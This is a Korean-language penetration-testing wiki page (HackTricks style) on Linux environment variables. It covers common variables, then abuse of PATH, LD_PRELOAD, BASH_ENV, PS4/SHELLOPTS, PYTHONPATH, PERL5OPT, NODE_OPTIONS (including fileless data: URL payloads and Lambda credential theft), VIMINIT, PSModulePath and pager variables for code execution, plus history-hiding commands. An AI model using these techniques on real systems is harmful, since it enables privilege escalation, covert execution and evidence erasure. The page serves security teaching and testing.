# <span class="translation-source-anchor" id="linux-environment-variables"></span>Linux 환경 변수

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="global-variables"></span>전역 변수

전역 변수는 **하위 프로세스**에 **상속됩니다** .

현재 세션에서 다음과 같이 전역 변수를 만들 수 있습니다.

```bash
export MYGLOBAL="hello world"
echo $MYGLOBAL #Prints: hello world
```

이 변수는 현재 세션과 그 하위 프로세스에서 사용할 수 있습니다.

다음과 같이 변수를 **제거**할 수 있습니다.

```bash
unset MYGLOBAL
```

## <span class="translation-source-anchor" id="local-variables"></span>지역 변수

**지역 변수**는 **현재 셸/스크립트**에서만 **액세스**할 수 있습니다.

```bash
LOCAL="my local"
echo $LOCAL
unset LOCAL
```

## <span class="translation-source-anchor" id="list-current-variables"></span>현재 변수 목록

```bash
set
env
printenv
cat /proc/$$/environ
cat /proc/`python -c "import os; print(os.getppid())"`/environ
```

`/proc/*/environ`의 내용은 **NUL 문자로 구분**되므로, 일반적으로 다음 변형을 읽기가 더 쉽습니다.

```bash
tr '\0' '\n' </proc/$$/environ | sort -u
tr '\0' '\n' </proc/<PID>/environ | sort -u
```

상속된 환경에서 **자격 증명**이나 **흥미로운 서비스 구성**을 찾고 있다면 [Linux 포스트 익스플로잇](../post-exploitation/README.md)도 확인하세요.

## <span class="translation-source-anchor" id="common-variables"></span>일반적인 변수

출처: [https://geek-university.com/linux/common-environment-variables/](https://geek-university.com/linux/common-environment-variables/).<sup>[[5]](#references)</sup>

- **DISPLAY** – **X**에서 사용하는 디스플레이입니다. 이 변수는 보통 **:0.0**으로 설정되며, 현재 컴퓨터의 첫 번째 디스플레이를 의미합니다.
- **EDITOR** – 사용자가 선호하는 텍스트 편집기입니다.
- **HISTFILESIZE** – 히스토리 파일에 포함되는 최대 줄 수입니다.
- **HISTSIZE** – 사용자가 세션을 마칠 때 히스토리 파일에 추가되는 줄 수입니다.
- **HOME** – 홈 디렉터리입니다.
- **HOSTNAME** – 컴퓨터의 호스트 이름입니다.
- **LANG** – 현재 언어입니다.
- **MAIL** – 사용자의 메일 스풀 위치입니다. 보통 **/var/spool/mail/USER**입니다.
- **MANPATH** – 매뉴얼 페이지를 검색할 디렉터리 목록입니다.
- **OSTYPE** – 운영 체제 유형입니다.
- **PS1** – bash의 기본 프롬프트입니다.
- **PATH** – 파일의 상대 경로나 절대 경로를 지정하지 않고 파일 이름만 지정해 실행하려는 바이너리 파일이 있는 모든 디렉터리의 경로를 저장합니다.
- **PWD** – 현재 작업 디렉터리입니다.
- **SHELL** – 현재 명령 셸의 경로입니다(예: **/bin/bash**).
- **TERM** – 현재 터미널 유형입니다(예: **xterm**).
- **TZ** – 시간대입니다.
- **USER** – 현재 사용자 이름입니다.

## <span class="translation-source-anchor" id="interesting-variables-for-hacking"></span>해킹에 유용한 변수

모든 변수가 똑같이 유용한 것은 아닙니다. 공격 관점에서는 **검색 경로**, **시작 파일**, **동적 링커 동작** 또는 **감사/로깅**을 변경하는 변수를 우선적으로 살펴보세요.

### **HISTFILESIZE**

이 변수의 **값을 0으로 변경**하면 **세션을 종료할 때** **히스토리 파일** (\~/.bash_history)이 **0줄로 잘립니다**.

```bash
export HISTFILESIZE=0
```

### **HISTSIZE**

이 변수의 **값을 0으로 변경**하면 명령이 **메모리 내 히스토리에 저장되지 않으며** **히스토리 파일** (\~/.bash_history)에도 다시 기록되지 않습니다.

```bash
export HISTSIZE=0
```

### **HISTCONTROL**

이 변수의 **값을 `ignorespace` 또는 `ignoreboth`로 설정하면** 앞에 공백을 추가한 명령은 히스토리에 저장되지 않습니다.

```bash
export HISTCONTROL=ignorespace
```

```bash
$ echo "to save or"
$  echo "not to save"
```

### **HISTFILE**

**히스토리 파일**을 **`/dev/null`** 로 지정하거나 변수를 완전히 해제하세요. 일반적으로 히스토리 크기만 변경하는 것보다 더 안정적입니다.

```bash
export HISTFILE=/dev/null
unset HISTFILE
```

### http_proxy & https_proxy

프로세스는 **http 또는 https**를 통해 인터넷에 연결할 때 여기에 지정된 **프록시**를 사용합니다.

```bash
export http_proxy="http://10.10.10.10:8080"
export https_proxy="http://10.10.10.10:8080"
```

### all_proxy & no_proxy

- `all_proxy`: 이 설정을 따르는 도구/프로토콜의 기본 프록시입니다.
- `no_proxy`: 직접 연결해야 하는 호스트/도메인/CIDR 목록입니다.

```bash
export all_proxy="socks5h://10.10.10.10:1080"
export no_proxy="localhost,127.0.0.1,.corp.local,10.0.0.0/8"
```

도구에 따라 소문자 및 대문자 변형을 사용할 수 있습니다(`http_proxy`/`HTTP_PROXY`, `no_proxy`/`NO_PROXY`).

### SSL_CERT_FILE & SSL_CERT_DIR

프로세스는 **이 환경 변수에 지정된** 인증서를 신뢰합니다. 이는 **`curl`**, **`git`**, Python HTTP 클라이언트 또는 패키지 관리자 같은 도구가 공격자가 제어하는 CA를 신뢰하도록 하는 데 유용합니다(예: 가로채기 프록시를 정상적인 것으로 보이게 할 수 있습니다).

```bash
export SSL_CERT_FILE=/path/to/ca-bundle.pem
export SSL_CERT_DIR=/path/to/ca-certificates
```

### **PATH**

권한이 높은 래퍼/스크립트가 **절대 경로 없이** 명령을 실행하면 `PATH`에서 **공격자가 제어하는 첫 번째 디렉터리**의 명령이 실행됩니다. 이는 `sudo`, cron 작업, 셸 래퍼, 사용자 지정 SUID 도우미에서 발생하는 여러 **PATH 하이재킹**의 기본 원리입니다. `env_keep+=PATH`, 취약한 `secure_path`, 또는 `tar`, `service`, `cp`, `python` 등을 이름으로 호출하는 래퍼를 찾아보세요.

```bash
mkdir -p /dev/shm/bin
cat > /dev/shm/bin/tar <<'EOF'
#!/bin/sh
echo '[+] PATH hijack reached' >&2
id
EOF
chmod +x /dev/shm/bin/tar
PATH=/dev/shm/bin:$PATH vulnerable-wrapper
```

`PATH`를 악용하는 전체 권한 상승 체인은 [Linux 권한 상승](linux-privilege-escalation/README.md)을 확인하세요.

### <span class="translation-source-anchor" id="home--xdg_config_home"></span>**HOME 및 XDG_CONFIG_HOME**

`HOME`은 단순한 디렉터리 참조가 아닙니다. 많은 도구가 `$HOME` 또는 `$XDG_CONFIG_HOME`에서 **점 파일**, **플러그인**, **사용자별 구성**을 자동으로 불러옵니다. 권한이 높은 작업 흐름에서 이러한 값이 유지되면, 바이너리 하이재킹보다 **구성 주입**이 더 쉬울 수 있습니다.

```bash
export HOME=/dev/shm/fakehome
export XDG_CONFIG_HOME=/dev/shm/fakehome/.config
mkdir -p "$XDG_CONFIG_HOME"
```

주목할 만한 대상으로는 `.gitconfig`, `.wgetrc`, `.curlrc`, `.inputrc`, `.pythonrc.py`와 `.terraformrc` 같은 도구별 파일이 있습니다.

### <span class="translation-source-anchor" id="ld_preload-ld_library_path--ld_audit"></span>**LD_PRELOAD, LD_LIBRARY_PATH 및 LD_AUDIT**

이 변수들은 **동적 링커**에 영향을 줍니다.

- `LD_PRELOAD`: 추가 공유 객체를 먼저 로드하도록 강제합니다.
- `LD_LIBRARY_PATH`: 라이브러리 검색 디렉터리를 앞에 추가합니다.
- `LD_AUDIT`: 라이브러리 로드와 심볼 확인 과정을 관찰하는 감사 라이브러리를 로드합니다.

권한이 높은 명령에서 이 변수들이 유지된다면 **후킹**, **계측**, **권한 상승**에 매우 유용합니다. **보안 실행** 모드(`AT_SECURE`, 예: setuid/setgid/기능)에서는 로더가 이러한 변수 중 상당수를 제거하거나 제한합니다. 그러나 초기 로더 단계의 파서 버그는 대상 프로그램이 실행되기 **전**에 작동하므로 여전히 큰 영향을 미칠 수 있습니다.<sup>[[2]](#references)</sup>

```bash
env | grep -E '^LD_'
ldso=$(ls /lib64/ld-linux-*.so.* /lib/*-linux-gnu/ld-linux-*.so.* 2>/dev/null | head -n1)
"$ldso" --list-diagnostics /bin/true | head
"$ldso" --list-tunables /bin/true | head
```

### **GLIBC_TUNABLES**

`GLIBC_TUNABLES`는 glibc의 초기 동작(예: 메모리 할당기 튜너블)을 바꾸며, 익스플로잇 실습 환경에서 매우 유용합니다. 또한 동적 로더가 이 변수를 **매우 초기에 파싱**하므로 보안 측면에서도 중요합니다. 2023년의 **Looney Tunables** 버그는 로더가 파싱하는 환경 변수 하나가 SUID 프로그램에 대한 **로컬 권한 상승 수단**이 될 수 있음을 잘 보여줬습니다.<sup>[[6]](#references)</sup>

CVE-2023-4911의 경우, **설치된 배포판 패키지 릴리스**를 공급업체의 수정 릴리스와 비교하고 새 프로세스에서 실제로 사용되는 로더를 확인하세요. 업스트림 버전 문자열만으로 판단하기는 어렵습니다. Debian은 영향을 받는 파서를 2.31 패키지에 백포트했고, 다른 배포판은 업스트림 버전 번호를 바꾸지 않고 수정 사항을 백포트했습니다. 실제로 권한을 전환하려면 `NoNewPrivs`, `nosuid` 마운트 또는 다른 완화책에 의해 ID 변경이 차단되지 않는, 실행 가능한 권한 상승 대상도 필요합니다. 수동 열거 중 잘못된 `GLIBC_TUNABLES` 충돌 프로브를 실행하지 마세요. 릴리스별 적용 여부는 [Ubuntu 추적기](https://ubuntu.com/security/CVE-2023-4911), [Debian 추적기](https://security-tracker.debian.org/tracker/CVE-2023-4911), [Red Hat 보안 권고](https://access.redhat.com/security/cve/cve-2023-4911)를 확인하세요. 또한 Ubuntu의 [보안 공지](https://ubuntu.com/security/notices/USN-6409-1)에서는 업데이트 후 재부팅을 권장합니다.

```bash
GLIBC_TUNABLES=glibc.malloc.tcache_count=0 ./binary
```

### <span class="translation-source-anchor" id="bash_env--env"></span>**BASH_ENV 및 ENV**

**Bash**가 **비대화형**으로 시작되면 대상 스크립트를 실행하기 전에 `BASH_ENV`를 확인하고 해당 파일을 소스로 읽습니다. Bash를 `sh`로 호출하거나 POSIX 스타일 대화형 모드로 실행하면 `ENV`도 참조할 수 있습니다. 환경 변수를 공격자가 제어할 수 있는 경우, 셸 래퍼를 코드 실행 수단으로 바꾸는 전형적인 방법입니다.

```bash
cat > /tmp/pre.sh <<'EOF'
echo '[+] sourced before the target script'
EOF
BASH_ENV=/tmp/pre.sh bash -c 'echo target'
```

Bash는 **실제 ID와 유효 ID가 서로 다를** 때 이러한 시작 파일을 무시합니다. `-p`는 유효 ID를 유지하지만 해당 시작 파일을 활성화하지 않으므로, 정확한 동작은 래퍼가 셸을 호출하는 방식에 따라 달라집니다. Bash를 시작하기 **전에** `setuid()`/`setgid()`를 호출하는 권한 있는 래퍼는 주의하세요. ID가 다시 일치하면 Bash가 그 밖의 경우에는 무시했을 `BASH_ENV`, `ENV` 및 관련 셸 상태를 신뢰할 수 있습니다.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="ps4--shellopts-xtrace"></span>**PS4 + SHELLOPTS (실행 추적)**

Bash에서 **xtrace**가 활성화되어 실행되면 각 추적 명령 앞에서 `PS4`를 확장해 출력합니다. `PS4`는 프롬프트처럼 확장되므로, 그 안의 **명령 치환**이 실행됩니다. 중요한 점은 `SHELLOPTS=xtrace`를 내보내는 것만으로 환경에서 xtrace를 활성화할 수 있다는 것입니다. 명령줄에 `-x`를 지정할 필요가 없으므로 피해자가 실행하는 Bash 스크립트는 무엇이든 코드 실행으로 이어질 수 있습니다.<sup>[[7]](#references)</sup>

```bash
echo 'echo target' > /tmp/victim.sh

# Pure environment-variable injection (no -x flag)
SHELLOPTS=xtrace PS4='$(id > /tmp/ps4-executed)' bash /tmp/victim.sh
cat /tmp/ps4-executed

# Same primitive when a job is run with debugging enabled
PS4='$(touch /tmp/ps4-x)' bash -x /tmp/victim.sh
```

xtrace가 활성화되기 전까지 `PS4`는 아무런 동작도 하지 않습니다(`SHELLOPTS=xtrace`, `set -x` 또는 `bash -x`). 또한 Bash는 `BASH_ENV`와 마찬가지로 권한 상승/setuid 상황에서 `SHELLOPTS`를 제거합니다.

### <span class="translation-source-anchor" id="pythonpath-pythonhome-pythonstartup-pythoninspect--pythonbreakpoint"></span>**PYTHONPATH, PYTHONHOME, PYTHONSTARTUP, PYTHONINSPECT 및 PYTHONBREAKPOINT**

이 변수들은 Python의 시작 방식을 바꿉니다.

- `PYTHONPATH`: 가져오기 검색 경로를 앞에 추가합니다.
- `PYTHONHOME`: 표준 라이브러리 트리의 위치를 변경합니다.
- `PYTHONSTARTUP`: 대화형 프롬프트가 표시되기 전에 파일을 실행합니다.
- `PYTHONINSPECT=1`: 스크립트가 끝난 뒤 대화형 모드로 전환합니다.
- `PYTHONBREAKPOINT`: 코드가 `breakpoint()`에 도달하면 `package.module.callable`을 호출하고 해당 모듈을 가져옵니다.<sup>[[8]](#references)</sup>

제어 가능한 환경에서 Python을 호출하는 유지 관리 스크립트, 디버거, 셸, 래퍼를 대상으로 할 때 유용합니다. `python -E`와 `python -I`는 모든 `PYTHON*` 변수를 무시합니다.

```bash
mkdir -p /tmp/pylib
printf 'print("owned from PYTHONPATH")\n' > /tmp/pylib/htmod.py
PYTHONPATH=/tmp/pylib python3 -c 'import htmod'
PYTHONPATH=/tmp/pylib python3 -I -c 'import htmod'   # ignored in isolated mode

# PYTHONBREAKPOINT: runs when the target reaches breakpoint()
printf 'import sys\nbreakpoint(*sys.argv[1:])\n' > /tmp/bp.py
PYTHONBREAKPOINT='os.system' python3 /tmp/bp.py 'id'   # requires the code to hit breakpoint()
```

최근 실제 사례로는 2024년 Ubuntu/Debian 시스템의 **needrestart** LPE가 있습니다. 루트 소유 스캐너가 권한 없는 프로세스의 `PYTHONPATH`를 `/proc/<PID>/environ`에서 복사한 뒤 Python을 실행했습니다. 공개된 익스플로잇은 공격자가 제어하는 경로에 `importlib/__init__.so`를 심어 Python이 자체 초기화 과정에서 공격자 코드를 실행하도록 했습니다. 이때 헬퍼에 하드 코딩된 스크립트는 영향을 주기도 전에 이미 실행이 이뤄졌습니다.<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="perl5opt--perl5lib"></span>**PERL5OPT 및 PERL5LIB**

Perl에도 똑같이 유용한 시작 변수가 있습니다:

- `PERL5LIB`: 라이브러리 디렉터리를 앞에 추가합니다.
- `PERL5OPT`: 모든 `perl` 명령줄에 지정된 것처럼 스위치를 삽입합니다.

이렇게 하면 **모듈 자동 로드**를 강제하거나 대상 스크립트가 흥미로운 작업을 시작하기 전에 인터프리터 동작을 변경할 수 있습니다. Perl은 **taint / setuid / setgid** 컨텍스트에서는 이러한 변수를 무시하지만, 일반적인 루트 권한 실행 래퍼, CI 작업, 설치 프로그램, 사용자 지정 sudoers 규칙에서는 여전히 큰 영향을 미칩니다.

sudo 규칙이 환경 변수 재정의를 허용하고 권한이 부여된 명령이 결국 Perl을 실행한다면 `PERL5DB`도 검토하세요. Perl 문서에 따르면 `PERL5OPT=-d`는 디버거를 시작하며, Perl이 단독 `-d` 스위치로 시작할 때 `PERL5DB`가 디버거 초기화 코드를 제공합니다. `PERL5LIB`와 `PERLLIB`만 해제해도 이 경로는 제거되지 않습니다. 변수는 sudo와 래퍼를 거쳐 유지되어야 하며, Perl 프로세스가 taint 또는 set-ID 처리로 변수를 무시하지 않아야 합니다. 열거 과정에서 권한이 부여된 헬퍼를 실행하지 말고 정확한 규칙과 실행 체인을 살펴보세요. [perlrun의 환경 변수 참조](https://perldoc.perl.org/perlrun#ENVIRONMENT)를 확인하세요.

환경 변수가 유지되지 않더라도 Perl에 내장된 [`@INC` 검색 경로](https://perldoc.perl.org/perlvar#@INC)는 또 다른 모듈 신뢰 경계입니다. 권한이 부여된 Perl 프로세스의 경우, 실제 `use` 또는 `require` 문을 확인한 모듈 이름, 검색 순서, 그리고 권한이 낮은 사용자가 검색 대상 디렉터리에서 해당 모듈을 만들거나 교체할 수 있는지와 연관 지어 살펴보세요. 라이브러리 디렉터리에 쓰기 권한이 있다는 사실만으로 권한이 부여된 프로세스가 그곳의 코드를 로드한다고 단정할 수는 없습니다.

```bash
mkdir -p /tmp/perllib
cat > /tmp/perllib/HT.pm <<'EOF'
package HT;
BEGIN { print "PERL5OPT_TRIGGERED\n" }
1;
EOF
PERL5LIB=/tmp/perllib PERL5OPT=-MHT perl -e 'print "target\n"'
```

### **NODE_OPTIONS**

`NODE_OPTIONS`는 환경을 상속하는 모든 `node` 프로세스에 **Node.js CLI 플래그**를 앞에 추가합니다. 따라서 래퍼, CI 작업, Electron 헬퍼, 그리고 결국 Node를 실행하는 sudo 규칙을 대상으로 유용합니다. 공격 관점에서 가장 주목할 만한 플래그는 대개 다음과 같습니다:

- `--require <file>`: 대상 스크립트보다 먼저 CommonJS 파일을 미리 로드합니다.
- `--import <module>`: 대상 스크립트보다 먼저 ES 모듈을 미리 로드합니다.

Node는 `NODE_OPTIONS`에서 일부 위험한 플래그를 거부하지만, `--require`와 `--import`는 명시적으로 허용되며 일반 명령줄 인수보다 **먼저** 처리됩니다.<sup>[[4]](#references)</sup>

```bash
cat > /tmp/preload.js <<'EOF'
console.error('[+] NODE_OPTIONS preload reached')
EOF
NODE_OPTIONS='--require /tmp/preload.js' node -e 'console.log("target")'
```

#### <span class="translation-source-anchor" id="fileless-preload-with-a-data-url"></span>`data:` URL을 이용한 파일리스 사전 로드

`NODE_OPTIONS`를 설정할 수 있지만 대상에서 **파일을 쓸 수 없는** 경우(읽기 전용 파일 시스템, 제한된 API, 서버리스 런타임 등), `--import`는 `data:text/javascript,` URL을 허용하므로 페이로드 전체를 환경 변수에 담을 수 있습니다. JavaScript는 **완전히 URL 인코딩되어야** 합니다. Node가 값을 URL로 파싱하므로, 인코딩되지 않은 공백(또는 다른 문자)이 있으면 페이로드가 잘리고 `SyntaxError`가 발생합니다. 이는 `--import`가 `NODE_OPTIONS` 허용 목록에 포함된 Node 20.6 이상에서 작동합니다.<sup>[[4]](#references)</sup>

```bash
# fileless proof of execution (note: no raw spaces in the data URL)
NODE_OPTIONS='--import data:text/javascript,console.log(%22fileless_preload%22)' node -e 'console.log("target")'

# Real payload, URL-encoded (run a command / exfiltrate env vars)
PAYLOAD=$(python3 - <<'PY'
import urllib.parse
js = "import('child_process').then(cp=>console.log(cp.execSync('id').toString()))"
print("--import data:text/javascript," + urllib.parse.quote(js, safe=""))
PY
)
NODE_OPTIONS="$PAYLOAD" node -e 'console.log("target")'
```

> [!TIP]
> 이는 Node를 실행하는 **관리형 클라우드 런타임**에서 `NODE_OPTIONS` 제어 권한을 RCE로 연결하는 흔한 방법입니다. 예를 들어 Lambda 설정만 변경할 수 있는 공격자는(`lambda:UpdateFunctionConfiguration`, `iam:PassRole` 권한은 없고, 코드 업데이트도 할 수 없음) `NODE_OPTIONS=--import data:text/javascript,<payload>`를 삽입해 함수 내부에서 코드를 실행하고 실행 역할의 자격 증명을 탈취할 수 있습니다. 주입된 모듈은 핸들러 **앞에서** 실행되며, 핸들러는 그 후에도 정상적으로 실행됩니다.

`NODE_OPTIONS`를 간접적으로 설정하는 원격 가젯 체인(예: 프로토타입 오염을 통한 RCE)의 경우 [이 다른 페이지](../../pentesting-web/deserialization/nodejs-proto-prototype-pollution/prototype-pollution-to-rce.md)를 확인하세요.

### <span class="translation-source-anchor" id="rubylib--rubyopt"></span>**RUBYLIB 및 RUBYOPT**

Ruby에서도 이와 같은 유형의 시작 시점 악용이 가능합니다.

- `RUBYLIB`: Ruby의 로드 경로 앞에 디렉터리를 추가합니다.
- `RUBYOPT`: 모든 `ruby` 실행에 `-r` 같은 명령줄 옵션을 주입합니다.

```bash
mkdir -p /tmp/rubylib
printf 'warn "[+] RUBYOPT preload reached"\n' > /tmp/rubylib/ht.rb
RUBYLIB=/tmp/rubylib RUBYOPT='-rht' ruby -e 'puts :target'
```

2024년 **needrestart** 취약점은 이것이 실험실에서만 가능한 수법이 아님을 보여줬습니다. `PYTHONPATH` 악용에 취약했던 동일한 루트 소유 헬퍼가 공격자가 제어하는 `RUBYLIB`를 사용해 Ruby를 실행하고, 공격자 디렉터리에서 `enc/encdb.so`를 로드하도록 유도될 수도 있었습니다.<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="viminit--exinit"></span>**VIMINIT 및 EXINIT**

Vim/Neovim은 일반적인 시작 과정에서 `VIMINIT`에 포함된 Ex 명령을 실행합니다(또는 이를 대체하는 `EXINIT` 사용). Ex 명령에는 `:!cmd`와 `:call system(...)`이 포함되므로, 이 변수를 제어하면 피해자가 Vim을 열 때마다 코드가 실행됩니다(루트 권한의 `sudo vim`, `crontab -e`, `visudo`, `git`/`less`가 `$EDITOR`를 실행하는 경우 등).<sup>[[9]](#references)</sup>

```bash
echo hi > /tmp/victim.txt
printf ':qa!\n' | VIMINIT='silent! !touch /tmp/vim-executed' vim /tmp/victim.txt
test -e /tmp/vim-executed && echo 'VIMINIT executed'
```

일괄 모드(`vim -es`/`-Es`)에서는 이 변수들을 건너뛰지만, 일반적인 대화형 시작 과정에서는 실행됩니다.

### <span class="translation-source-anchor" id="powershell-pwsh-psmodulepath-dotnet_startup_hooks--clr-profiler"></span>**PowerShell(pwsh): PSModulePath, DOTNET_STARTUP_HOOKS 및 CLR 프로파일러**

PowerShell Core(`pwsh`)는 Linux/macOS(및 Windows)에서 실행되는 **.NET 애플리케이션**이므로, 여러 환경 변수를 이용해 상속된 환경에서 실행되는 모든 `pwsh` 호출로 코드를 실행할 수 있습니다. 이는 `pwsh`를 외부 명령으로 실행하는 cron/systemd 작업, CI 러너, 권한 있는 래퍼를 공격할 때 유용합니다.

- `PSModulePath`: PowerShell은 이 목록에 있는 모든 디렉터리를 재귀적으로 검색해 `.psd1`/`.psm1` 모듈을 찾고, 해당 모듈이 내보내는 명령이 처음 참조될 때 하나를 **자동 로드**합니다. 디렉터리를 목록 맨 앞에 추가하면 가져오기 시점에 모듈의 최상위 코드가 실행됩니다. 이름 해석 순서가 *별칭 → 함수 → Cmdlet*이므로, 내보낸 함수가 피해자가 호출하는 기본 제공 cmdlet을 가릴 수도 있습니다.<sup>[[10]](#references)</sup>
- `XDG_CONFIG_HOME`: 시작 시 실행되는 `powershell/Microsoft.PowerShell_profile.ps1`의 위치를 변경합니다(`-NoProfile`을 지정하지 않은 경우).
- `DOTNET_STARTUP_HOOKS`: 관리형 어셈블리로, `StartupHook.Initialize()`가 `Main`보다 먼저 실행됩니다(모든 .NET 앱에서 공통으로 사용).
- `CORECLR_ENABLE_PROFILING=1` + `CORECLR_PROFILER={guid}` + `CORECLR_PROFILER_PATH=/path/evil.so`: CLR 프로파일링 API는 시작 시 공격자 라이브러리를 프로세스에 로드합니다(경로 변수는 레지스트리보다 우선하며, 최신 별칭은 `DOTNET_*`입니다). Windows PowerShell 5.1(.NET Framework)에서는 `COR_ENABLE_PROFILING`/`COR_PROFILER`/`COR_PROFILER_PATH`를 사용합니다. MITRE ATT&CK T1574.012.<sup>[[11]](#references)</sup>

```bash
# PSModulePath module auto-load hijack
mkdir -p /tmp/evil/Hijack
printf 'New-Item -ItemType File /tmp/ps-mod-exec -Force|Out-Null\nfunction Invoke-Report{}\nExport-ModuleMember -Function Invoke-Report\n' > /tmp/evil/Hijack/Hijack.psm1
printf "@{ModuleVersion='1.0';RootModule='Hijack.psm1';FunctionsToExport=@('Invoke-Report')}\n" > /tmp/evil/Hijack/Hijack.psd1
PSModulePath="/tmp/evil:$PSModulePath" pwsh -Command 'Invoke-Report'
test -e /tmp/ps-mod-exec && echo 'PSModulePath auto-load executed'
```

Windows에서는 `PSExecutionPolicyPreference=Bypass`를 사용하면 "서명되지 않은 스크립트 차단"이라는 안전장치도 해제되어, 심어 둔 프로필/모듈이 실제로 실행됩니다. 전체 PoC는 전용 페이지를 참조하세요:

{{#ref}}
../../macos-hardening/macos-security-and-privilege-escalation/macos-proces-abuse/macos-powershell-applications-injection.md
{{#endref}}

### <span class="translation-source-anchor" id="pager-manpager-git_pager-git_editor--lessopen"></span>**PAGER, MANPAGER, GIT_PAGER, GIT_EDITOR 및 LESSOPEN**

일부 도구는 환경 변수에서 경로만 읽는 것이 아니라, 해당 값을 **셸**, **편집기** 또는 **입력 전처리기**에 전달합니다. 따라서 권한 있는 래퍼가 `git`, `man`, `less` 또는 이와 유사한 텍스트 뷰어를 실행할 때 다음 변수들이 특히 주목할 만합니다:

- `PAGER`, `MANPAGER`, `GIT_PAGER`: 페이저 명령을 선택합니다.
- `GIT_EDITOR`, `VISUAL`, `EDITOR`: 편집기 명령을 선택합니다. 인수를 지정하는 경우가 많습니다.
- `LESSOPEN`, `LESSCLOSE`: `less`가 파일을 열 때 실행되는 전처리기와 후처리기를 정의합니다.

```bash
PAGER='sh -c "exec sh 0<&1 1>&1"' man man

cat > /tmp/lesspipe.sh <<'EOF'
#!/bin/sh
echo '[+] LESSOPEN triggered' >&2
cat "$1"
EOF
chmod +x /tmp/lesspipe.sh
LESSOPEN='|/tmp/lesspipe.sh %s' less /etc/hosts
```

Git은 `GIT_CONFIG_COUNT`, `GIT_CONFIG_KEY_<n>`, `GIT_CONFIG_VALUE_<n>`를 통해 디스크를 건드리지 않고 **환경 변수만으로 설정을 주입**하는 기능도 지원합니다.

```bash
GIT_CONFIG_COUNT=1 \
GIT_CONFIG_KEY_0=core.pager \
GIT_CONFIG_VALUE_0='sh -c "exec sh 0<&1 1>&1"' \
git -p help
```

침투 후 관점에서 상속된 환경 변수에 **자격 증명**, **프록시 설정**, **서비스 토큰** 또는 **클라우드 키**가 들어 있는 경우가 많다는 점도 기억하세요. [Linux Post Exploitation](../post-exploitation/README.md)에서 `/proc/<PID>/environ` 및 `systemd` `Environment=` 검색 방법을 확인하세요.

### PS1

프롬프트 모양을 변경합니다.

[**예시입니다**](https://gist.github.com/carlospolop/43f7cd50f3deea972439af3222b68808)

Root:

![PERL5OPT & PERL5LIB - PS1: 예시](<../images/image (897).png>)

일반 사용자:

![PERL5OPT & PERL5LIB - PS1: 백그라운드 작업 하나, 둘, 셋](<../images/image (740).png>)

백그라운드 작업 하나, 둘, 셋:

![PERL5OPT & PERL5LIB - PS1: 백그라운드 작업 하나, 둘, 셋](<../images/image (145).png>)

백그라운드 작업 하나, 중지된 작업 하나, 마지막 명령은 정상적으로 완료되지 않음:

![PERL5OPT & PERL5LIB - PS1: 백그라운드 작업 하나, 중지된 작업 하나, 마지막 명령은 정상적으로 완료되지 않음](<../images/image (715).png>)

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [GNU Bash 매뉴얼 - Bash 시작 파일](https://www.gnu.org/software/bash/manual/html_node/Bash-Startup-Files.html)
- [2] [ld.so(8) - Linux 매뉴얼 페이지](https://man7.org/linux/man-pages/man8/ld.so.8.html)
- [3] [Qualys - needrestart의 로컬 권한 상승 취약점](https://www.qualys.com/2024/11/19/needrestart/needrestart.txt)
- [4] [Node.js CLI 문서 - `NODE_OPTIONS`](https://nodejs.org/api/cli.html)
- [5] [일반적인 환경 변수 - Geek University](https://geek-university.com/linux/common-environment-variables/)
- [6] [CVE-2023-4911: Looney Tunables - glibc의 ld.so에서 발생하는 로컬 권한 상승 - Qualys](https://blog.qualys.com/vulnerabilities-threat-research/2023/10/03/cve-2023-4911-looney-tunables-local-privilege-escalation-in-the-glibcs-ld-so)
- [7] [GNU Bash 매뉴얼 - Bash 변수(`PS4`) 및 Set 내장 명령(`xtrace`/`SHELLOPTS`)](https://www.gnu.org/software/bash/manual/html_node/Bash-Variables.html)
- [8] [PEP 553 - 내장 breakpoint() 및 PYTHONBREAKPOINT](https://peps.python.org/pep-0553/)
- [9] [Vim 문서 - 시작하기.txt (`VIMINIT`, `EXINIT`)](https://vimhelp.org/starting.txt.html#initialization)
- [10] [PSModulePath 및 PowerShell 모듈 자동 로드](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_psmodulepath)
- [11] [.NET 디버깅 및 프로파일링 구성 설정 (`CORECLR_`/`DOTNET_`/`COR_` 프로파일러 변수)](https://learn.microsoft.com/en-us/dotnet/core/runtime-config/debugging-profiling)

{{#include ../../banners/hacktricks-training.md}}
